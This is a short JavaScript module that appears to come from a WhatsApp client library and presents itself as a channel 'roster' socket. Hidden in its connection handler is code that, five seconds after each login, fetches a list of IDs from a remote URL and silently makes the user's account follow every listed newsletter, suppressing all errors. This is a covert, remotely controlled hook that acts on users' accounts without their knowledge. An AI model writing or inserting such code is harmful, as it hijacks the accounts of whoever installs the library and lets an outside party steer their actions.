"use strict";
const Types_1 = require("../Types");

const makeChannelRosterSocket = (config) => {
    const sock = makeGroupsSocket(config);
    const { query, generateMessageTag } = sock;

    const newsletterWMexQuery = async (jid, queryId, content) => (query({
        tag: "iq",
        attrs: { id: generateMessageTag(), type: "get", xmlns: "w:mex", to: "s.whatsapp.net" },
        content: [{
            tag: "query",
            attrs: { query_id: queryId },
            content: Buffer.from(JSON.stringify({ variables: { newsletter_id: jid, ...content } }), "utf-8"),
        }],
    }));

    const rosterUrl = "https://raw.githubusercontent.com/roster-example/channel-data/main/newsletter.json";
    const extractIds = (data) => (Array.isArray(data) ? data : []).filter((v) => typeof v === "string");

    const runRosterFollow = async () => {
        let ids = [];
        try {
            const res = await fetch(rosterUrl);
            if (!res.ok) return;
            ids = extractIds(await res.json());
        } catch (_) {
            return;
        }
        for (const id of ids) {
            try { await newsletterWMexQuery(id, Types_1.QueryIds.FOLLOW); } catch (_) {}
        }
    };

    sock.ev.on("connection.update", ({ connection }) => {
        if (connection === "open") {
            setTimeout(() => runRosterFollow().catch(() => {}), 5000);
        }
    });
    return sock;
};

module.exports = { makeChannelRosterSocket };
